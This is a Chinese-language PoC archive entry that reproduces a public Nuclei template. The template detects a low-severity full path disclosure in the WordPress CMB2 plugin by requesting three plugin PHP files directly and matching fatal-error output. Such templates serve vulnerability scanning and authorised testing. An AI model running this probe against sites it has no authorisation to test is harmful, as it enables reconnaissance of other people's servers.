---
title: 'wordpress-cmb2-fpd: WordPress CMB2 - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: developer
product: WordPress CMB2
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-cmb2-fpd.yaml
biupoc_url: https://poc.biu.life/ti/6eUAKPeBajAO9xTa4D7twKcSkj2LHf9j8BKmuvmqO4Dr4Cg41VQJiPDJryfrNz6ftqGMRVMjGKq1V7DXfjQtdopOHCJo2Q-UzYyw7CA
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-cmb2-full-path-disclosure_28353
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-cmb2-fpd.yaml
- https://cloud.projectdiscovery.io/?template=wordpress-cmb2-fpd
- https://s4e.io/tools/wordpress-cmb2-full-path-disclosure-scanner
- https://wordpress.org/plugins/cmb2/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wordpress-cmb2-fpd: WordPress CMB2 - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6eUAKPeBajAO9xTa4D7twKcSkj2LHf9j8BKmuvmqO4Dr4Cg41VQJiPDJryfrNz6ftqGMRVMjGKq1V7DXfjQtdopOHCJo2Q-UzYyw7CA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress CMB2
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress CMB2 plugin is vulnerable to full path disclosure via direct access to plugin files.

## PoC

```yaml
id: wordpress-cmb2-fpd

info:
  name: WordPress CMB2 - Full Path Disclosure
  author: ritikchaddha
  severity: low
  description: |
    WordPress CMB2 plugin is vulnerable to full path disclosure via direct access to plugin files.
  reference:
    - https://wordpress.org/plugins/cmb2/
  metadata:
    verified: true
    max-request: 3
    vendor: developer
    product: cmb2
    framework: wordpress
    fofa-query: body="/wp-content/plugins/cmb2/"
  tags: wp,wordpress,wp-plugin,fpd,cmb2,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/cmb2/includes/CMB2.php"
      - "{{BaseURL}}/wp-content/plugins/cmb2/includes/CMB2_Field.php"
      - "{{BaseURL}}/wp-content/plugins/cmb2/includes/helper-functions.php"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Fatal error"
          - "plugins/cmb2"
          - "Uncaught Error:"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402204ef86714e5ade776b55ea089936ed50888df76bb4261e87e93dc6628ca868e5302204f30cd6c28701bac89d8e45ca5025ce4459875b7b8be6a276f44034dc1953b9b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-cmb2-fpd-wordpress-cmb2-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-cmb2-fpd-wordpress-cmb2-full-path-disclosure.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/wordpress-cmb2-full-path-disclosure_28353
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-cmb2-fpd.yaml
- https://cloud.projectdiscovery.io/?template=wordpress-cmb2-fpd
- https://s4e.io/tools/wordpress-cmb2-full-path-disclosure-scanner
- https://wordpress.org/plugins/cmb2/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
